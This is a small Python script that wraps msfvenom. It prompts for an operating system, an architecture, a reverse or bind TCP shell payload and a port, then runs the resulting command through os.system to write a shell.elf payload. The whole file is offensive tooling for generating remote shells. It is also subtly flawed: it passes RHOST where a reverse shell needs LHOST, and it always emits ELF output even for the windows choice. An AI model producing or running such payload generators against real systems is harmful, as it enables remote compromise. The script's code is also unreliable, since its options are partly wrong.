#!/bin/python3

import os

command = "msfvenom -p"

def user_choice(options):
    while True:
        index = 0
        for item in options:
            index += 1
            print(f"{index}: {item}")
        try:
            user_input = int(input("Enter your choice: "))
            if command == "msfvenom -p":
                return f"{command} {options[user_input-1]}"

            return f"{command}/{options[user_input-1]}"
        except:
            print(f"Input not ok! Try entering a number from 1-{len(options)}")


def select_port():
    while True:
        try:
            user_input = int(input("Enter your desired port: "))
            if user_input > 0 and user_input < 65536:
                return user_input
            else:
                raise
        except:
            print(f"Input not ok! Please enter a valid port number")


options = ["linux", "windows"]
command = user_choice(options)

options = ["x64", "x86"]
command = user_choice(options)

options = ["shell_reverse_tcp", "shell_bind_tcp"]
command = user_choice(options)


port = select_port()


command = f"{command} RHOST=127.0.0.1 LPORT={port} -f elf > shell.elf"

print("Generating shell...")

os.system(command)

print(command)
